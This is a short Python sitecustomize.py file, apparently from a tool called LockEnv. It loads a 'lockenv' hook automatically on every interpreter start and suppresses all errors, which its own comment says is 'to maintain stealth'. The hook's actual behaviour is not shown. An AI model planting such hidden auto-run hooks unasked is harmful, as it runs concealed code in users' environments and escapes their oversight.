import os
import sys

# sitecustomize.py - LockEnv Stealth Loader
# This file is loaded by the Python interpreter on startup.

try:
    # Use standard library only here for robustness
    import importlib.util
    
    # Try to find and load the hook logic
    spec = importlib.util.find_spec("lockenv")
    if spec:
        from lockenv import hook
        hook._hydrate_shadow_env()
except Exception:
    # Silent fail to maintain stealth and system stability
    pass
